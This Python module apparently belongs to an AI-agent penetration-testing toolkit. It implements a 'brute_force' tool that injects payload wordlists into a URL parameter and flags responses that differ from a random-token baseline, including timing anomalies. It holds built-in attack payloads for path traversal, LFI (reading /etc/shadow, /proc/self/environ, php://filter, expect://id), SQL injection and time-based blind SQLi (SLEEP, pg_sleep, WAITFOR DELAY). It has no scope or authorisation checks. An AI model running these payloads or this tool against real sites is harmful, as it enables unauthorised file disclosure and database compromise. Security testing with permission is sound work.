"""Brute-force with curated + operator-supplied wordlists for the attacks that
want a real payload list rather than fuzz.py's tiny built-ins: path traversal,
LFI, SQLi, and timing/side-channel probes (blind SQLi, padding-oracle style).

Two things fuzz.py doesn't do are the whole point here:
- CUSTOM wordlists: the operator can paste a raw list (e.g. exported from Burp
  Intruder) and run it directly, alone or merged with the curated set.
- TIME-delta detection: a blind/side-channel bug leaves status AND length
  identical - the only signal is that a true branch runs measurably slower. So
  we measure response time against a random-token baseline and flag entries that
  are >=2x the median (or beyond N stddev), which is the actual blind-SQLi /
  padding-oracle tell, not a 200-vs-404 difference.

Curated lists come from a local SecLists clone at _corpus_src/SecLists (override
with C0MR4DE_SECLISTS_DIR), exactly like payloads.py reads PayloadsAllTheThings.
Absent the clone, a compact built-in list per category keeps the tool working -
the same graceful degradation as fuzz.py's _PATHS/_FILES. The baseline-noise
calibration (so a blanket-200/403 WAF can't turn every entry into a false
positive) is reused wholesale from fuzz.py rather than reinvented."""
from __future__ import annotations

import os
import secrets
import statistics
import time
from pathlib import Path

import httpx

from c0mr4de.tools.base import Tool
from c0mr4de.tools.fuzz import _calibrate, _is_noise

_REPO = Path(__file__).resolve().parent.parent.parent

# alias -> canonical category
_ALIASES = {
    "traversal": "traversal", "path_traversal": "traversal", "dir_traversal": "traversal",
    "directory_traversal": "traversal", "lfd": "traversal",
    "lfi": "lfi", "rfi": "lfi", "file_inclusion": "lfi",
    "sqli": "sqli", "sql": "sqli", "sql_injection": "sqli",
    "timing": "timing", "side_channel": "timing", "sidechannel": "timing", "time_based": "timing",
    "blind": "timing", "blind_sqli": "timing", "padding_oracle": "timing",
}

# canonical category -> candidate SecLists files (first that exists wins)
_SECLISTS = {
    "traversal": ["Fuzzing/LFI/LFI-Jhaddix.txt",
                  "Fuzzing/LFI/LFI-gracefulsecurity-linux.txt"],
    "lfi": ["Fuzzing/LFI/LFI-gracefulsecurity-linux.txt",
            "Fuzzing/LFI/LFI-Jhaddix.txt",
            "Fuzzing/LFI/LFI-gracefulsecurity-windows.txt"],
    "sqli": ["Fuzzing/SQLi/Generic-SQLi.txt",
             "Fuzzing/SQLi/quick-SQLi.txt"],
    "timing": ["Fuzzing/SQLi/Generic-BlindSQLi.fuzzdb.txt",
               "Fuzzing/SQLi/Generic-TimeBased-SQLi.txt"],
}

# Compact, high-signal fallbacks used when the SecLists clone is absent. Kept
# short so a run stays fast and the list fits a weak model's context if fed back.
_BUILTIN = {
    "traversal": [
        "../etc/passwd", "../../etc/passwd", "../../../etc/passwd", "../../../../etc/passwd",
        "../../../../../etc/passwd", "....//....//....//etc/passwd",
        "..%2f..%2f..%2fetc%2fpasswd", "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "..\\..\\..\\windows\\win.ini", "....\\\\....\\\\windows\\win.ini",
        "/etc/passwd", "file:///etc/passwd",
    ],
    "lfi": [
        "/etc/passwd", "/etc/shadow", "/etc/hosts", "/proc/self/environ", "/proc/self/cmdline",
        "../../../../etc/passwd", "php://filter/convert.base64-encode/resource=index.php",
        "php://filter/read=string.rot13/resource=index.php", "expect://id", "data://text/plain,<?php phpinfo();?>",
        "C:\\windows\\win.ini", "..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
    ],
    "sqli": [
        "'", "''", "' OR '1'='1", "' OR 1=1-- -", "\" OR \"1\"=\"1", "' OR 1=1#",
        "admin'-- -", "1' ORDER BY 1-- -", "1' UNION SELECT NULL-- -",
        "') OR ('1'='1", "1 AND 1=1", "1 AND 1=2", "%27%20OR%201=1--",
    ],
    "timing": [
        "' OR SLEEP(5)-- -", "\" OR SLEEP(5)-- -", "' AND SLEEP(5)-- -", "1) OR SLEEP(5)-- -",
        "' OR pg_sleep(5)-- -", "'; WAITFOR DELAY '0:0:5'-- -", "1 AND SLEEP(5)",
        "' RLIKE SLEEP(5)-- -", "' OR BENCHMARK(5000000,MD5(1))-- -", "'||pg_sleep(5)--",
    ],
}

_TIMING_CATS = {"timing"}

# How many random tokens to time for the baseline, and the thresholds for calling
# a response "significantly slower". Literal to the spec: flag at >=2x median OR
# beyond N stddev; the small absolute floor stops sub-100ms jitter from firing.
_TIMING_SAMPLES = 5
_TIMING_STDDEV_N = 3.0
_TIMING_MIN_DELTA = 0.5    # seconds a hit must exceed the median by, at minimum


def categories() -> list[str]:
    """Canonical category names, for the UI/error messages."""
    return sorted(set(_ALIASES.values()))


def _seclists_dir() -> Path:
    env = os.environ.get("C0MR4DE_SECLISTS_DIR")
    return Path(env) if env else (_REPO / "_corpus_src" / "SecLists")


def _clean(lines, cap: int) -> list[str]:
    """Drop blanks/comments, dedupe (order-preserving), cap. Shared by every source."""
    seen, out = set(), []
    for raw in lines:
        ln = raw.strip()
        if not ln or ln.startswith("#"):
            continue
        if ln in seen:
            continue
        seen.add(ln)
        out.append(ln)
        if len(out) >= cap:
            break
    return out


def _from_seclists(category: str, cap: int) -> list[str]:
    base = _seclists_dir()
    if not base.exists():
        return []
    for rel in _SECLISTS.get(category, []):
        f = base / rel
        if f.is_file():
            try:
                return _clean(f.read_text(encoding="utf-8", errors="ignore").splitlines(), cap)
            except Exception:  # noqa: BLE001
                continue
    return []


def _load_words(category: str, custom_wordlist: str, merge_builtin: bool, cap: int) -> tuple[list[str], str]:
    """Resolve the wordlist and say where it came from. Custom (operator-pasted)
    wins; the curated SecLists/built-in set is used alone when there's no custom,
    or appended when merge_builtin is set."""
    custom = _clean((custom_wordlist or "").splitlines(), cap) if custom_wordlist else []
    curated = _from_seclists(category, cap)
    src_curated = "SecLists" if curated else "built-in"
    if not curated:
        curated = _BUILTIN.get(category, [])
    if custom and not merge_builtin:
        return custom[:cap], f"custom ({len(custom)} entries)"
    if custom:
        merged = _clean(custom + curated, cap)
        return merged, f"custom + {src_curated}"
    return curated[:cap], src_curated


def _probe_timed(c, url) -> tuple[int, int, float]:
    t0 = time.perf_counter()
    try:
        r = c.get(url)
        return r.status_code, len(r.content), time.perf_counter() - t0
    except httpx.HTTPError:
        return 0, 0, time.perf_counter() - t0


def _timing_baseline(c, make_url, n: int = _TIMING_SAMPLES) -> list[float]:
    """Time n known-nonexistent requests so a real hit's delay is measured against
    the target's own normal latency, not an absolute guess."""
    times = []
    for _ in range(n):
        _, _, dt = _probe_timed(c, make_url(f"c0mr4de-{secrets.token_hex(12)}"))
        times.append(dt)
    return times


def _timing_hit(dt: float, base: list[float]) -> bool:
    """True if dt is significantly slower than the baseline: >=2x the median, or
    beyond N stddev - but always at least _TIMING_MIN_DELTA slower, so page jitter
    doesn't produce phantom side-channel 'hits'."""
    if not base:
        return False
    med = statistics.median(base)
    if dt - med < _TIMING_MIN_DELTA:
        return False
    if dt >= 2 * med:
        return True
    if len(base) > 1:
        sd = statistics.pstdev(base)
        return sd > 0 and dt >= med + _TIMING_STDDEV_N * sd
    return False


def _brute(client, make_url, words, timing: bool) -> dict:
    """The core run, client-injected so it's testable without a socket (mirrors how
    fuzz.py's calibration is tested with a fake client). Returns a structured result
    the formatter turns into text."""
    sigs, blanket = _calibrate(client, make_url)
    base_times = _timing_baseline(client, make_url) if timing else []
    rows = []
    for w in words:
        status, length, dt = _probe_timed(client, make_url(w))
        noise = _is_noise(status, length, sigs)
        slow = _timing_hit(dt, base_times) if timing else False
        # A timing hit survives even when status/length look like noise - that's the
        # whole point of a side channel (identical response, different time).
        if not noise or slow:
            rows.append({"word": w, "status": status, "length": length, "time": dt, "slow": slow})
    return {"sigs": sigs, "blanket": blanket, "rows": rows,
            "base_median": statistics.median(base_times) if base_times else None,
            "timing": timing, "count": len(words)}


def _format(res: dict, category: str, source: str) -> str:
    out = [f"brute-forced {res['count']} '{category}' entries ({source})."]
    if res["blanket"] is not None:
        out.append(f"WARNING: random nonexistent values also return {res['blanket']} "
                   f"(baseline={sorted(res['sigs'])}) - a blanket WAF/catch-all. A matching "
                   f"status/length does NOT confirm a hit and is filtered out below.")
    if res["timing"]:
        med = res["base_median"]
        out.append(f"timing baseline median = {med:.3f}s; entries >=2x that (or beyond stddev) are "
                   f"flagged TIMING - the blind/side-channel signal." if med is not None
                   else "timing enabled.")
    lines = []
    for r in sorted(res["rows"], key=lambda r: (not r["slow"], -r["length"])):
        mark = "  <<< TIMING" if r["slow"] else ""
        lines.append(f"  {r['status']}  len={r['length']:<6} t={r['time']:.3f}s  {r['word']}{mark}")
    out.append("Interesting (differs from the nothing-here baseline, timing hits first):\n" +
               ("\n".join(lines) if lines else "  (none)"))
    out.append("TIP: re-fetch an interesting entry with http_request to read its body, and CONFIRM "
               "a timing hit with verify_finding (repeat it - a one-off slow response can be noise).")
    return "\n".join(out)


def brute_force(url_with_fuzz: str, category: str = "traversal", custom_wordlist: str = "",
                merge_builtin: bool = False, timing: bool = False, limit: int = 80) -> str:
    """Brute-force a parameter with a curated or custom wordlist. Put the literal
    token FUZZ in the URL where each entry should go (e.g. 'http://t/view?file=FUZZ').
    category: traversal, lfi, sqli, timing. Set timing=true (auto for 'timing') to
    flag response-time anomalies - the real signal for blind SQLi / side channels."""
    if "FUZZ" not in url_with_fuzz:
        return "ERROR: put the literal token FUZZ in the URL where the wordlist should go, e.g. 'http://t/view?file=FUZZ'."
    cat = _ALIASES.get((category or "").lower().strip())
    if not cat:
        return f"unknown category '{category}'. Use one of: {', '.join(categories())}."
    cap = max(1, min(int(limit or 80), 2000))
    words, source = _load_words(cat, custom_wordlist, merge_builtin, cap)
    if not words:
        return (f"no wordlist for '{cat}'. Paste a custom_wordlist, or clone SecLists:\n"
                "  git clone --depth 1 https://github.com/danielmiessler/SecLists _corpus_src/SecLists\n"
                "(or set C0MR4DE_SECLISTS_DIR to an existing clone).")
    do_timing = bool(timing) or cat in _TIMING_CATS
    with httpx.Client(timeout=12, follow_redirects=False) as c:
        res = _brute(c, lambda w: url_with_fuzz.replace("FUZZ", w), words, do_timing)
    return _format(res, cat, source)


def list_brute_wordlists() -> str:
    """Which categories exist and whether the SecLists clone backing them is present."""
    base = _seclists_dir()
    present = []
    if base.exists():
        for cat, rels in _SECLISTS.items():
            if any((base / r).is_file() for r in rels):
                present.append(cat)
    return ("brute-force categories: " + ", ".join(categories()) +
            (f"\n(curated SecLists available for: {', '.join(sorted(present))})" if present else
             f"\nSecLists clone not found at {base} - built-in fallback lists are used."))


TOOLS = [
    Tool(
        name="brute_force",
        description=(
            "Brute-force a parameter with a curated or operator-supplied wordlist for path traversal, LFI, "
            "SQLi, or timing/side-channel probes (blind SQLi, padding-oracle). Put the token FUZZ in the URL "
            "where each entry goes (e.g. 'http://t/view?file=FUZZ'). category: traversal, lfi, sqli, timing. "
            "Pass custom_wordlist (newline-separated, e.g. a Burp Intruder export) to run your own list "
            "instead of the built-ins, or set merge_builtin=true to run both. timing=true (auto for 'timing') "
            "flags entries whose response time is >=2x the baseline median - the real blind/side-channel "
            "signal when status and length are identical. Curated lists come from a local SecLists clone; a "
            "compact built-in list is used if it's absent. Baseline-calibrated so a blanket WAF can't produce "
            "false positives. Confirm any hit with verify_finding."
        ),
        parameters={
            "type": "object",
            "properties": {
                "url_with_fuzz": {"type": "string", "description": "URL containing the literal token FUZZ"},
                "category": {"type": "string", "description": "traversal, lfi, sqli, or timing"},
                "custom_wordlist": {"type": "string", "description": "newline-separated custom entries (optional)"},
                "merge_builtin": {"type": "boolean", "description": "also include the curated/built-in list with the custom one"},
                "timing": {"type": "boolean", "description": "flag response-time anomalies (auto-on for 'timing')"},
                "limit": {"type": "integer"},
            },
            "required": ["url_with_fuzz"],
        },
        fn=brute_force,
    ),
]
